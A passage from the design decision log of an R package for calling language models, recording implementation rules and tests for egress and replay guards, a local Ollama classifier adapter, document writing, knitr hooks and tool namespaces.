  2. A root run's frozen safety record carries `ollama_local_only = settings_local_only("ollama")`
     (`gateway_run_safety()`: P06's `safety_snapshot()` plus the field; only the user file and the
     session layer relax it, D-094; options, project files, registered specs and `.opts` (refused,
     D-102) cannot; D-017 item 2; 07 sections 2.1, 5); child runs inherit it (P06's `run_new()`); a
     `.run = FALSE` session gets it when started (Task 10 starts pending runs through
     `gateway_run_start()`). Egress is judged under that record: `gateway_run()` hands it to
     `gateway_guards()` and `gateway_run_start()`, `router_guards()` reads the record of the run
     driving the session (`gateway_run_record()`), and `egress_state()`, `egress_require()`,
     `egress_local_only()` and `egress_can_ask()` take `safety` (default `egress_safety()`: the
     record of the run on the call stack, an empty one for a run without one, `NULL` outside a run);
     an Ollama exemption needs both the live control and the record, and asking needs the record's
     `can_prompt`.
  3. The guards follow the effective endpoint of the session's own provider record (D-020 item 1,
     D-099): `gateway_egress()` passes `egress_state(<record>)` to `egress_require(pid, st)`, and
     `egress_check(id)` is `egress_require(pid, egress_state(provider_get(id)))`; exempt only
     offline, or loopback with Ollama's local-only control in force; skipped when the asking run
     sends no automatic context (`gateway_run_context()`; IC-29, contract 7.8).
  4. The call's `replay =` overrides the process mode (contract 3.1, IC-45):
     `gateway_replay_guard()` (`replay = "auto"` runs in a replaying process, `"replay"` refuses an
     unrecorded provider in one that is not); a routed session reads the driving call's `replay =`
     (`gateway_run_replay()`) in `router_guards()` and `router_fallback()`.
  5. `.opts$system1_images` is refused on a conversational route before anything is created
     (`gptr_error_invalid_argument`, `arg = ".opts$system1_images"`; 07 section 4); `.opts$images`
     attaches images to a conversation.
  6. Colon model ids stay whole (IC-74): `gateway_model_ref()` resolves whole through
     `model_resolve()`; `router:<name>` must name a registered router (process-wide or the session's
     own), else `gptr_error_unknown_model`; `router_model()` reads `:<suffix>` as a thinking level
     only when it is one (`fake2:high` keeps it); on a continuation a session-registered provider's
     bare id means its first model.
  7. Test adaptations: the pending-session test calls `ev_drain()` after `gc()` (D-085);
     `local_trust_record()` is deleted from test-skill-discover.R (D-092 item 7 done).
- Contract-visible: the refusals of items 5 and 6; the run safety record field `ollama_local_only`;
  P08's egress helpers take `safety`, `egress_check(provider_id)` keeps its signature; no section
  amended.
- Tests: test-gptr-gateway.R: 6 "Task 9 adaptations" blocks + 6 (session's own provider record,
  routed replay =, routed `.opts$context = "none"`, frozen record in router.call, bare session
  provider id, registered `router:<name>`). Evidence: progress/P08.md Task 9.
- Open: P06's `run_route()` catches every `router.call` error and `route_default()` checks neither
  egress nor replay (P06 should re-signal `gptr_error_egress`/`gptr_error_not_recorded` or guard the
  fallback); P13's `s1_guards()` still judges egress by the process-wide record of the id (D-120
  item 14).

## D-115 - P13 classifier route core: model-level type, preflight first, guards, images, provenance, unknowns (2026-10-05)
- Rule: Task 8 (`R/s1-route.R`, `R/s1-client.R`) per IC-74 (07 sections 2-5) and D-076, D-077,
  D-078, D-080; the plan's 8 tests verbatim except item 4's assertion:
  1. `s1_is_classifier()` and `s1_target_of()` read the resolved model's type (P05's
     `model_resolve(strict = FALSE)`), the provider's only for a model without one; a classifier
     reference whose provider is not registered is `gptr_error_unknown_model`.
  2. `s1_call()` and `s1_decide()` run `s1_ready()` (P05's `provider_preflight()`, or
     `s1_emu_ready()`) before the call's values are read or any state is built; the checked model
     (with its discovery evidence) feeds the decision limits (D-077), the cache identity and the
     provenance; the run's frozen `run$opts$safety` reaches `s1_request(opts$safety)` (NULL outside
     a run: P05's strict local-only default).
  3. Every provider that is not `offline` goes through `egress_check()` (loopback exempt there,
     never the `local` hint); the call's `replay =` decides the replay guard as
     `gateway_replay_guard()` does (D-114 items 3-4).
  4. A native target's `meta$calibrated` is NA unless the adapter states it, combined conservatively
     with cached elements (`s1_calibration()`); emulation is FALSE (D-078 item 4); the plan's
     `expect_true(attr(d, "meta")$calibrated)` for P01's fake (which states NA) is
     `expect_identical(..., NA)`.
  5. `meta` gains `provider`, `api`, `execution` (`"native"`/`"emulated"`), `locality`,
     `model_digest`, `server_version` and `calibration_provenance` (`s1_meta()`), from
     `s1_request()`'s provenance, or the target's model for a call answered from the cache.
  6. Unknown usage counts and cost stay NA in `meta$usage` and the log row (D-076); a call answered
     entirely from the cache has known zero usage and logs no row.
  7. A cached record that `s1_cache_answer()` rejects is a miss (D-080 item 5).
  8. `.opts$system1_images` is refused (`gptr_error_invalid_argument`) unless the native model's
     decision record says `images = TRUE` (emulation and Jev refuse them, never drop them); their
     ordered digests and MIME types join the cache key (`s1_cache_identity()`); `s1_request()`
     passes them as `opts$images` (encoding and size limits are the Ollama adapter's).
  9. `s1_engine()` gives "fake" for `fake-classifier` (contract 12.1); `.opts$output = "factor"`
     applies to choices only; an all-NA score summary says `mean NA`; `s1_decide()` refuses
     duplicated argument names and its no-key message names a local decision model.
  10. An answered choice or score whose confidence is unknown (an empty probability map) is inside
      any uncertain band above 0 (NA, the given value, the `uncertain()` result, or
      `gptr_error_s1_uncertain` saying "or unknown"); a failed element (NA confidence) still stays
      out; an `uncertain()` function's value is checked (a score a number in [0, levels - 1], a
      decision TRUE or FALSE) (07 section 3).
- Contract-visible: the `meta` fields of item 5; `meta$calibrated` and unknown usage NA (items 4,
  6); the `gptr_error_s1_uncertain` message; no section amended.
- Tests: test-s1-route.R: the plan's 8 Task 8 blocks + 8 IC-74/IC-47 blocks + "an answer whose
  confidence is unknown is inside the uncertain band (IC-74)" and "a value from an uncertain()
  function must be a value of the question". Evidence: progress/P13.md Task 8.

## D-116 - P10 member closures: refused doc edits error, execute-only members safe, hidden members unlisted (2026-10-05)
- Rule: members and `gptr_ns` nodes (`R/tool-namespace.R`) follow contract 10.6, IC-37 and P02's
  formals rule:
  1. `member_edit()` signals `gptr_error_tool` (`tool = "edit"`, `status = "error"`, the result
     text) when `doc.edit` answers an `is_error` result (contract 7.0); the direct tool returns the
     routed result.
  2. An execute-only member's fallback `fun` passes `ctx_default(NULL)` (contract 10.6) and calls an
     inlined closure on the inlined `base::environment()`, so no schema property shadows its locals.
  3. Hidden plugin members (IC-37) are neither listed nor resolved: `ns_plugin_keys()` (non-hidden
     namespaced keys of `registry_all("tool")`, lazy placeholders kept, contract 10.8) feeds
     `ns_plugin_namespaces()` and `names.gptr_ns()`.
  4. `ns_names()` and `.DollarNames.gptr_ns()` also catch the warning of a `pattern` that is not a
     regular expression and fall back to a prefix match.
  5. Documentation only: `member_describe()`'s roxygen says "rule R4", not an Rd link.
  6. A schema that is a `function(ctx)` (contract 9.1) gives the member `...` (P02's
     `spec_tool_fun()`); its arguments are the input.
  7. `ns_fun_formals()` reads `formals(args(fun))` (`...` when NULL), so a primitive `fun` keeps its
     arguments.
  8. Member bodies inline `base::missing()`, `base::substitute()`, `base::list()` and call `fun`
     through a symbol that names no formal (`member_fun`, dot-prefixed until unique), so no argument
     shadows the call machinery; a `fun` error's call still reads `member_fun(...)`.
- Contract-visible: none (plan signatures, classes, condition fields and texts kept).
- Tests: test-tool-namespace.R: 8 blocks (47 expectations), "an execute-only member gets the process
  ctx ..." to "a plugin namespace registered before a member of that name is refused once".
  Evidence: progress/P10.md Task 8.

## D-117 - P15 IDE backend and transcript appends: final empty line is clean, .R only, lines redacted (2026-10-05)
- Rule: `doc_ide_upsert()` and `doc_transcript_append()` (`R/doc-io.R`) keep the plan's interfaces;
  new helper `doc_ide_clean(buffer, path)`; `doc_upsert()` sends `rstudio`/`positron`/`vscode` sites
  to `doc_ide_upsert()` (meets D-107 item 4's Task 11 obligation); consent comes first, a local
  model's tag reaches the buffer's header and nothing calls a provider (IC-74):
  1. A buffer is clean when it equals the file's lines, or those lines plus `""` for a file that
     ends in a newline (report 14 section 4.3: a clean RStudio/VS Code buffer is saved, a clean
     Positron buffer written on disk); without a final newline that empty line is an edit.
  2. Transcript lines are appended only to an `.R` transcript (contract 11.5); any other format
     returns FALSE, writes nothing and emits no event.
  3. Transcript lines are redacted with the `persist` profile before the `document_write` event and
     the write (IC-74).
- Contract-visible: none.
- Open (plan behaviour, until a real IDE confirms buffer forms): Positron's clean branch writes on
  disk without moving the cursor; a document that is not RStudio's active editor is not edited
  (needs `getSourceEditorContext(id)`); a CRLF buffer may read dirty; a buffer whose only change
  removed the final empty line reads clean.
- Tests: test-doc-io.R: 7 blocks under the D-117 header (52 expectations, after the plan's five);
  every later plan count for `test-doc-io.R` is 52 higher (on top of D-096 and D-109). Evidence:
  progress/P15.md Task 11.

## D-118 - P10 search and help: only resolvable hits with own kinds, ctx for sources, hidden help, UTF-8 safe (2026-10-05)
- Rule: `gptr$search()` and `gptr$help()` (`R/tool-namespace.R`); the BM25 port, catalog and R help
  pages are the plan's:
  1. The index is built over row numbers, so each hit keeps its own `kind`; only `member`, `plugin`
     and `deferred` hits take their tool's catalog line as `signature`.
  2. `search_sources()` passes the live session's ctx, else `ctx_default(session)` (contract 10.6,
     IC-69).
  3. `ns_search_docs()` offers namespaced tools only in namespaces `ns_plugin_namespaces()` offers,
     un-namespaced ones only when `ns_member_ok()` accepts them (IC-37).
  4. `member_help()` shows a plugin spec only through `ns_plugin_spec()` (`ns_resolve()`'s rule:
     offered namespace, not hidden, a `fun` or an `execute`; IC-37), else R help answers.
  5. `ns_tool_help()` reads `ns_fun_formals()` (D-116 item 7), so a primitive's arguments are
     listed.
  6. `ns_r_help()` answers "No help found for '<topic>' in package '<package>'." for a package that
     is not installed.
  7. A `skill.catalog`/`mcp.catalog` answer that is not one non-NA string adds no document (contract
     7.0).
  8. `search_utf8()` (`as_utf8()`, then invalid bytes to U+FFFD with `iconv(sub = replacement_sub)`)
     cleans source `id`/`text`/`kind`, catalog text and `bm25_tokenize()` input; valid text
     tokenizes as before.
- Contract-visible: none.
- Tests: test-tool-namespace.R: 5 blocks (33 expectations), "gptr$search() offers only what
  resolves; ..." to "gptr$search() indexes text that is not valid UTF-8 instead of failing".
  Evidence: progress/P10.md Task 9.

## D-119 - P15 replay decisions: stale is not_recorded, answerless S2, own skip frame, undone/hand-edited rows (2026-10-05)
- Rule: `R/doc-replay.R` follows contract 2.2, 7.15, IC-45 and architecture 6.9.3; signatures are
  the plan's; new helper `doc_s2_answer(rec)`:
  1. A stale block under `replay` signals `c("stale_block", "not_recorded")` with `document` and
     `block` (contract 2.2).
  2. `doc_s2_answer()` turns an empty or non-text S2 answer into NULL (replayed without `last_text`;
     a reconstruction says the answer was not recorded), as P06's `session_replay_apply()` requires;
     a team whose children gave no text passes NULL.
  3. `doc_skip_old()` marks only the innermost `gptr_source()` frame of the site's own document; its
     knitr branch `doc_knitr_skip(paste0("gptr-", id))` came with Task 16 (D-130).
  4. `children=` entries without both a name and a session id are skipped.
  5. An undone block under `record` regenerates with every driver, without `replay_downgraded` (G7
     section 3.8).
  6. Under base `source()`/Rscript a hand-edited block in `live`/`record` downgrades to replay
     (`replay_downgraded`) first; "Overwrite it?" is asked only under a driver that can skip the old
     block.
  7. A hand-edited block whose `prompt=` or `args=` hash changed is stale (IC-45): `replay` signals
     item 1's error; `auto`/`live`/`record` take item 6's overwrite path, never silently; user code
     wins only while both match.
- Contract-visible: none.
- Tests: test-doc-replay.R: 9 blocks (97 expectations) after the plan's six, "replay calls no
  provider, runs no discovery and keeps local provenance (IC-74)" (zero discovery, preparation and
  HTTP calls; provider `ollama`, model `qwen3:8b`) to "children entries without a name or a session
  id are skipped". Evidence: progress/P15.md Task 12.

## D-120 - P13 native Ollama System One adapter (IC-74, task 8b): validation, limits, admission, frozen replay (2026-10-05)
- Rule: `R/s1-ollama.R` implements `07-local-ollama.md` sections 2-6 (no plan text); readings beyond
  its words:
  1. Wire shape from Ollama's System One reference (report 04b):
     `{model, state, questions, images?}`; questions keyed by id (`criteria` an object for choices,
     an array for scores); answers keyed by id (`noul`, or `choice` or `score`/`legend`, with
     `probabilities`, `confidence`); `usage {input_tokens, output_tokens}`; errors `{"error"}` with
     400/404/413/500. The six `fixtures/ollama/` are synthetic; only the gated live test checks
     them.
  2. A wire confidence must lie within 0.01 (`s1_ollama_conf_tol`) of `1 - H(p) / log(N)`, a missing
     one is computed so; a missing or empty probability map is `s1_response`; an answer naming
     another model (after `:latest` normalisation) is refused; a score legend must name exactly the
     levels (the canonical legend is the request's).
  3. Limits 64 questions, 26 options/levels, 64 KiB text, 32 MiB image bodies; a decision record
     (`max_questions`, `max_options`, `max_request_bytes_*`) only lowers them. Question and image
     problems (MIME png/jpeg/webp matching the bytes) are `gptr_error_invalid_argument` before any
     request; an empty or oversized state fails alone (`gptr_error_s1_validation`; `s1_request()`
     records any `gptr_error_s1` from `build` as that element's failure: NA plus the `s1_errors`
     warning in a vector, the error in a scalar call); a context overflow is Ollama's error.
  4. `s1_ollama_ready()` refuses a decision model whose discovered weights are not GGUF
     (`gptr_error_not_available`; a bare catalog name reads its `:latest` entry of the same digest;
     an unknown format is left to the server).
  5. A process-wide slot table keyed by the endpoint's canonical origin admits requests per server
     across calls (07 sections 2, 6); a slot is held to `done()` and returned on exit.
  6. No credential is looked up or sent for the `ollama-system-one` api (07 section 3).
  7. A live call prepares a native Ollama model named by reference through P05's `model_prepare()`
     (contract 7.5; discovers only missing or stale evidence, refuses a forbidden endpoint before
     any request); a provider spec is only preflighted.
  8. Every cached native answer is also pinned with its identity (adapter, digest, server version,
     locality); under replay (the call's `replay =`, else the process mode) a native target is
     frozen (no discovery, preflight or request) and answers come only through pins; an inconsistent
     pin is `gptr_error_not_recorded`, a missing pin is a miss.
  9. `s1_guards()` runs the replay guard before `egress_check()`: a replay miss is `not_recorded`,
     never `gptr_error_egress`.
  10. The first byte may take 120 s (`s1_ollama_first_byte`); the idle timeout stays 30 s.
  11. `builtin_system1()` registers
      `gptr_adapter("ollama-system-one", transport = "http_json", classify =
      list(build = s1_ollama_build, parse = s1_ollama_parse))` (done by D-124 item 1).
  12. A native Ollama model without `max_active` gets one active request per server
      (`s1_ollama_max_active`), for the per-call cap and the per-server gate; only an explicit
      decision record raises it, under `gptr.s1_max_active` (a `max_active` beyond the integer range
      means no own limit below that cap).
  13. Probability sums, choice support and score reconstruction are checked at 5e-5 per value
      (`s1_ollama_round_tol`, Ollama's four-decimal rounding); `s1_answer_probs()`,
      `s1_parse_choice()`, `s1_parse_score()` take the tolerance as a last argument defaulting to
      TypeSafe's 0.005, which the common dispatch recheck keeps; item 2's 0.01 confidence slack is
      unchanged.
  14. Closed by D-146: `s1_guards()` judges egress on `target$provider`
      (`egress_check(id, provider)`).
  15. Open (P05, with P08 routing): offline replay works for `ollama/clef`, `ollama/clef-flash` and
      classifier provider specs; a discovered tag (`ollama/clef-flash:latest`) resolves as chat
      without discovery and is refused; until then record and replay under the bare catalog name or
      a provider spec.
- Contract-visible: new adapter api `ollama-system-one` (IC-74); a replay miss at a remote endpoint
  is `not_recorded` instead of `gptr_error_egress` (item 9); no contract section amended (item 14
  needs one).
- Tests: test-s1-ollama.R (new, 20 blocks); test-live-ollama-s1.R (new, gated, 3); test-s1-route.R:
  Task 8's preflight test passes `replay = "auto"`; harness `local_s1_ollama_adapter()`. Evidence:
  progress/P13.md Task 8b.

## D-121 - P10 builtin:tools: outside instructions at level 1, direct plot errors, edit risk, direct values (2026-10-05)
- Rule: `builtin:tools` (`R/tool-namespace.R`, `R/tool-read.R`); member signatures, classes, fields,
  Pi's texts, schemas, snippets, guidelines and fragments are the plan's:
  1. `tool_path_risk()` reads an `instructions` file outside `project_root()` as `outside` (level 1,
     04 section 9.4); writes keep IC-54's level 3.
  2. `tool_plot_execute()` attaches only for a nested member call (`member_nested(ctx)`); a direct
     `plot` returns an error result saying to call `gptr$plot()` inside `r` (IC-37).
  3. `tool_risk_write()` reads edits through `tool_edit_input_edits()` (`patch`, else `edits`, else
     top-level `oldText`/`newText`), as `tool_edit_execute()` applies them.
  4. Direct `read` and `describe` results carry `value` (contract 10.6): `read_lines_of()` builds
     the `gptr_lines` shared by `read_lines_value()` and `read_file()`; `describe` returns a
     `gptr_text`.
  5. `member_execute()` binds a `gptr_ns_session` marker for a direct call; `ns_current_session()`
     takes the innermost of it and the r-call marker, so direct `help`, `search` and `out` use their
     own ctx's session.
  6. The read risk treats only `^skill:([^/]+)/(.+)$` (`read_resolve()`'s pattern) as a skill
     pseudo-path.
- Contract-visible: none.
- Tests: test-tool-namespace.R: 5 blocks after the plan's 16 (unchanged), "instructions files read
  at 0 only in the project; ..." to "only skill:<name>/<path> is a skill pseudo-path for the read
  risk"; outside P10 (expectations unchanged): test-prompt-sections.R `aa_early` at order 1;
  test-agent-run.R's two fallback-freeze tests and the test-session-budget.R budget test call
  `local_without_builtin("tools")` (report02 harness). Evidence: progress/P10.md Task 10.

## D-122 - P15 builtin:documents: route, recovery, doc.edit guards, inert queues, rewind entries, redaction (2026-10-05)
- Rule: `builtin:documents` (route `document` at order 50, the `documents` section, its hooks and
  the `doc.*` services); no signature, condition class, event payload, entry shape or section text
  changes. IC-74: console lines, rewind notes and System 1 one-line blocks are written only under
  write consent and redacted, a one-line block's `model=` is the model P13's `meta` names, and the
  route replays with no provider call or discovery:
  1. When the transcript question gives a console site, the route sets `call$top_level = TRUE`
     (IC-49, IC-52).
  2. A failing `doc_recover()` inside `match()` is a `registry_diagnostic()`; replay and recording
     go on (IC-45).
  3. `doc.edit` reads `oldText` and `old_text`; a hand-edited block whose body the edit tool changed
     is restored (md5 check) and the edit refused (contract 7.0, 7.10).
  4. `doc_set_inert()` never writes the notebook open in this Jupyter kernel (IC-50) or the script
     Rscript runs (D-109); item 15 marks their queued blocks.
  5. Rewind `gptr.doc_block` entries repeat the block's recorded format; records without a string
     `doc`/`block` are skipped.
  6. `doc_s1_summary()` of an all-NA score reads "mean NA", as P13's `s1_summary()`.
  7. `doc_format_of()` uses P01's `path_ext()` (FIX-5, CI-5, D-111 item 1); `".R"` has no extension.
  8. A `console:direct` line whose `status` is not `"ok"` is written as
     `# direct R (no model; <status>)` with `#~ ` code and no output; a payload without `status` ran
     (IC-49, 04 section 11.5).
  9. The transcript question is asked only in replay modes `auto`/`live`/`record` with `record` not
     `"off"` (IC-52).
  10. `doc.replay` of an undone team or fan-out block prints the undone notice, logs `skipped` and
      still returns the zero-request session (G7 section 3.8; 04 section 7.0).
  11. When `doc_recover()` wrote the document (site neither deferred nor console), the route locates
      the call again and keeps the new site if top level or block-nested (IC-51, IC-45).
  12. `doc.s1_block` redacts its `#> ` line with the `persist` profile (IC-74); the transcript
      writer redacts console lines and rewind notes (D-117 item 3).
  13. Only `insert`, `replace` and `stale-regenerate` records choose blocks to make inert or revive
      (G7 sections 3.8, 4.4; 04 section 7.15).
  14. `doc_touch()` (recovery plus re-location) also runs in `doc.replay` for a located top-level
      statement, a failing recovery being a diagnostic there too (IC-51, IC-47).
  15. For a queued document (`doc_queue_kind()`: `deferred`, `pending`), `doc_pending_inert()` gives
      a queued upsert the inert grammar or queues a `mark` for an on-disk block, rewrites the
      sidecar and emits `document_write` (kind `inert`); the hook's `gptr.doc_block` entries record
      backend `deferred` or `pending`; a redo revives the same way; `doc_apply_upserts()` drops a
      mark whose block is gone and treats a hand-edited one as a conflict (IC-50, IC-51, D-109);
      `doc_pending_open()` is shared with `doc_pending_add()`.
  16. `doc_edit_service()` returns an error tool result, without running the edit tool, for the
      bound running Rscript script or a bound notebook open in this kernel; an unbound document, or
      a bound notebook that is not open, still answers NULL (04 section 7.0).
- Contract-visible: none.
- Open (P10): fold `gptr$edit(replace_all = TRUE)` into each edit's `replaceAll` before
  `edit_route_document()` calls `doc.edit` (contract 7.0 has no `replace_all`).
- Open (P10): the `edit` and `write` tools can still rewrite an unbound running Rscript script or
  open notebook (`record = "off"`, no consent); P10 could refuse such paths, e.g. with
  `doc_queue_kind(path)`.
- Tests: test-doc-replay.R: 15 blocks under the D-122 headers; test-doc-formats.R: "an open notebook
  and the running script are never written; inert marks are queued"; test-doc-io.R: the FIX-5 block;
  `^doc-(formats|replay|io)$` also passes under `LC_ALL=C LANG=C`. Evidence: progress/P15.md
  Task 13.

## D-123 - P08 SDK verbs: start-time safety freeze and guards, one approval per gptr_cancel(), early export (2026-10-05)
- Rule: the plan's six verbs, signatures, classes and 13 tests are unchanged, except:
  1. A verb that starts a pending run takes the root run's record once (`gateway_run_safety()`, with
     protected `ollama_local_only`), runs `gateway_guards()` (egress, replay; the pending call's
     `replay =` and `.opts$context`, or for a queued follow-up the settings and process mode) under
     it before taking the pending options, then `gateway_run_start()` (IC-74, 07 section 5; IC-45;
     IC-29). A refusal leaves the session idle with its pending call and held record. Two phases
     (`sdk_check()`, `sdk_launch()`): `gptr_wait()` checks every listed session before starting any.
  2. One approved `gptr_cancel()` call consumes one token: `sdk_control_other()` checks once per
     call, before anything is aborted, when any named session is not the running one (IC-53 item 3).
  3. `export(gptr_return)` and `man/gptr_return.Rd` are taken in Task 10 (D-054: `gptr_shim()`
     rewrites to `gptr::gptr_return`); the other five verbs wait for Task 12's NAMESPACE (D-113
     item 3).
- Contract-visible: no signature or class changed; a verb-started run can now signal
  `gptr_error_egress` or `gptr_error_not_recorded` at start (call stays pending); `gptr_return`
  exported before Task 12.
- Tests: test-gptr-sdk.R: "a pending run freezes its safety record when a verb starts it (07
  section 5)", "starting a pending run re-checks egress and replay; a refusal keeps it pending",
  "gptr_wait() checks every session before it starts any; a refusal starts none", "one approved
  gptr_cancel() call may cancel a list of other sessions (IC-53)"; 2 coverage tests. Evidence:
  progress/P08.md Task 10.

## D-124 - P13 builtin:system1 registers ollama-system-one, Jev prices as a data frame; open {s1} alias gap (2026-10-05)
- Rule: section text, provider ids, URLs, keys, rate, model ids, route (order 10), section (T0,
  650, 150) and `s1.decide` are the plan's.
  1. `builtin_system1()` also registers the `ollama-system-one` adapter (IC-74; 07 sections 3 and 6;
     D-120 item 11).
  2. Jev provider `prices` is a one-row data frame ($0.042 per million input tokens, output and
     cache reads free, from 2026-09-15), as `kind_check_provider()` requires.
  3. Test-only: tests setting `GPTR_REPLAY = "live"` also set `options(gptr.replay)`; the IC-47
     `remote` spec names a loopback endpoint (D-099); mock servers start before `s1_fresh()`; the
     INFRA-18 choices test uses the mocked TypeSafe `/systemone` (P01's fake refuses undescribed
     choices, D-077) and asserts refused labels send nothing; the section test adds IC-74's local
     case (verified local classifier, no key: section shown).
  4. Open (P07 owner, coordinator): with only a verified local classifier, the section is shown but
     `prompt_s1_alias()` writes `jev` for `{s1}` (also in P15's `documents` section), which
     `s1_target()` resolves to `typesafe/jev-latest` and fails without a key; contract 9.3 fills
     `{s1}` with the configured System 1 alias (07 sections 1, 5, 6). Fix in `prompt_s1_alias()`:
     when `system1` is unset and `model_default("system1")` is not `typesafe/*`, write that
     reference quoted (`"ollama/clef-flash"`); test that the rendered `{s1}` is reachable without a
     key. Giving `jev` a local meaning in `s1_target()` instead would redirect a user's own
     `model = "jev"`; left to the coordinator.
- Contract-visible: none.
- Tests: Task 9 tests in test-s1-client.R, test-s1-route.R, test-s1-emulate.R (seven adapted per
  item 3; the built-in test also checks the adapter's transport and classify functions). Evidence:
  progress/P13.md Task 9.

## D-125 - P10 golden transcript: P07's token runner passes a real gptr_call to the context blocks (2026-10-05)
- Rule:
  1. `bench_case()` in `dev/bench/tokens/run.R` builds `input$call` with
     `call_new(context = ..., envir = home, args = list(opts = list()))` (contract 7.8; D-102
     item 6), so P09's `attached` block describes the objects. P10's `ns02b-data-first-pipe` row
     equals the plan (`2,1271,3280,130,0,0,4,1638,4014`); tolerances, gates, prefixes and P07's
     committed rows unchanged (P07's rows now measure `<attached>`, still below baseline:
     `ns02-mixed-model` `input_total` 5,750 < 6,088).
- Contract-visible: none.
- Tests: token bench `--check` (4 static prefixes, 3 golden transcripts within tolerance). Evidence:
  progress/P10.md Task 13.

## D-126 - P13 Jev router example: compaction keeps the phase, 120 s per router call, no lint suppression (2026-10-05)
- Rule: models, System 1 question, options, 16,000-character state, 0.5 threshold, edit/write
  switch, factory and the plan's five tests are the plan's.
  1. A `"compaction"` route returns `list(model = implement, state = request$state)`, with state
     `list(phase = "implementation", model = implement)` when an edit or write has succeeded since
     the last user message (P06 records a router state only on a model change; report 04
     section 4.9: classify once per session).
  2. No `nolint` block: usage notes are prose with inline code and name a prepared local decision
     model (IC-74) as a System 1 source.
  3. The example passes `timeout = 120` to `gptr_router()` (one System 1 request's longest wait,
     `s1_ollama_first_byte`; IC-69, IC-74); the header says a slower call falls back to the default
     chat model and the next request rates again.
- Contract-visible: none.
- Tests: test-s1-route.R: "the route keeps its phase across a compaction and plans without System
  1", "a compaction right after the first edit moves the router to implementation", "a System 1
  rating slower than 2 s still chooses the planner". Evidence: progress/P13.md Task 11.

## D-127 - P15 gptr_doc(), gptr_blocks(), gptr_cache(): locator-owned blocks, format by extension, safe prune (2026-10-05)
- Rule: signatures, listing columns, the control guard (IC-53), the sidecar rule (IC-51) and the
  plan's four tests are the plan's.
  1. In `gptr_blocks()` each top-level call owns the block its format's locator gives
     (`doc_text_locate()`, `doc_rmd_locate()`; notebooks `doc_rmd_owner()` over the calling cell's
     run); an unowned block is `stale`; `prompt` is one line (contract 11.5).
  2. `gptr_doc()` binds only `.R`, `.Rmd`, `.qmd`, `.ipynb`; an explicit `format` must be the
     extension's (or `"transcript"` for `.R`); a directory is refused (`invalid_argument`).
  3. `gptr_blocks()` of a missing file or a directory is `invalid_argument`, not
     `gptr_error_doc_write`.
  4. `gptr_cache("prune")` removes S2 answers only of blocks neither queued (sidecar, IC-50/IC-51,
     or this process's queue) nor in their existing document; a document it cannot read or parse
     keeps its answers (IC-47; contract 6.4). A `gptr.spill_days` that is not one non-negative
     number falls back to 7.
- Contract-visible: no section amended; items 2-3 signal `gptr_error_invalid_argument` (the
  condition contract 6.4 lists for `gptr_doc()`).
- Tests: test-doc-replay.R, Task 14 additions (D-127): 5 tests. Evidence: progress/P15.md Task 14.

## D-128 - P15 gptr_source(): UTF-8 parse, unreadable file invalid, replay chain kept, `ran`, parsed lines (2026-10-05)
- Rule: signature, evaluation loop, skip set and `action` values are the plan's.
  1. The document is parsed with `encoding = "UTF-8"`, so UTF-8 literals stay byte-exact under
     `LC_ALL=C` (IC-62).
  2. A missing file, a directory, a file not valid UTF-8 or an unreadable file is `invalid_argument`
     (`arg = "file"`, `expected = "a readable UTF-8 .R file"`) before any evaluation. Open (P15
     acceptance): `gptr_blocks()` still signals `doc_write` for `encoding`, `unreadable` and a
     malformed notebook.
  3. Test-only: the plan's two `expect_null(getOption("gptr.replay"))` tests begin with
     `withr::local_options(gptr.replay = NULL)` (setup.R sets it).
  4. Only a `replay` the caller gives is set as `gptr.replay` and restored; missing, it is validated
     and each call resolves through `replay_mode()`
     (`arg > gptr.replay > GPTR_REPLAY > settings > "auto"`; contract 7.8, IC-30). P25's vignette
     precompute under `GPTR_REPLAY=replay` must unset it or pass `replay = "auto"`.
  5. A stale block in the skip set without a logged write (no write consent, locked or conflicting
     document) reports action `ran`, status `stale`.
  6. Expressions map to blocks by srcref fields 7 and 8 (parsed lines; `#line` comments shift fields
     1 and 3). Open (P15 acceptance): `doc_stmt_by_expr()` and `doc_drop_ranges()` in `doc-blocks.R`
     still read fields 1 and 3.
- Contract-visible: no section amended (signature unchanged); `gptr_source()` signals
  `gptr_error_invalid_argument` (listed in contract 6.4) for an unreadable file; action `ran` for a
  stale block run without a write; roxygen documents items 4 and 5.
- Tests: test-doc-replay.R, Task 15 additions (D-128): 6 tests. Evidence: progress/P15.md Task 15.

## D-129 - P17 skill.body serves a registered skill only while its file exists and the project registry is current (2026-10-05)
- Rule: signature, return shape and conditions of `skill_body()` and the plan's 9 tests are
  unchanged.
  1. `skill_body()` serves a registered skill without a sync only while `skill_spec_current(spec)`
     holds: its `SKILL.md` exists (`skill_file_ok()`) and `skill_project_synced()` finds the
     registered `skills:project` group equal to what `skill_sync()` would write now (walk of the
     current project skill roots and relative `skills.paths`, `skill_group_sig()` compared; none
     registered for an untrusted or skill-less project). Otherwise it syncs and looks up again
     (IC-52; 04 section 10.1). `skill_sync()` uses the same helpers. No sync runs while the registry
     is current, also for a trusted relative `skills.paths` entry outside the root such as
     `../shared` (D-074 item 4). Not covered: a newly added user or package skill directory is seen
     at the next sync (`session_start`).
  2. Test-only: one test pins the catalog budget order `gptr.skills_budget`, `skills.budget`, 1,500,
     and that the `skills` section follows a budget too small for any entry.
- Contract-visible: none.
- Tests: test-skill-discover.R: 9 regression tests (32 expectations) after the plan's Task 4 tests;
  later counts for the file are 32 higher (Task 4 and acceptance 2b 195, Task 12 second command 418,
  acceptance 1 777, acceptance 4c 554). Evidence: progress/P17.md Task 4.

## D-130 - P15 knitr: redacted knit_print, hooks removed on a failed knit, nested knits keep the skip (2026-10-05)
- Rule: methods, `doc_knit_code()`, lazy `s3_register()` and chained hooks are the plan's. Also
  D-119 item 3: `doc_skip_old()` calls `doc_knitr_skip(paste0("gptr-", id))` for the `knitr` driver.
  1. Both `knit_print` methods pass their text through `redact(, "persist")` (IC-74; 07 section 6),
     as recorded blocks (D-122).
  2. `doc_knitr_skip()` also sets an `after.knit` hook (runs on success, error and interrupt);
     `doc_knitr_unhook(old, mine)` (internal, was `(old_label, old_doc)`) restores each hook only
     while it is still gptr's. On a knitr without `after.knit` the plan's behaviour remains.
  3. `doc_knitr_skip()` records the `knitr::knit()` depth (`doc_knit_depth()`); the hooks end the
     skip only at that depth or shallower, so a child knit or a knit or render run from a chunk
     never ends the parent's skip, and a skip set in a child ends with it.
  4. Test-only: the fixture path is `normalizePath(test_path())` before `local_project()`.
  5. `knit_print.gptr_session()` fences code with `doc_rmd_fence()` (one backtick longer than any
     leading backtick run, at least three).
- Contract-visible: none.
- Tests: test-doc-knitr.R: 7 additions under the D-130 header (37 expectations). Evidence:
  progress/P15.md Task 16.

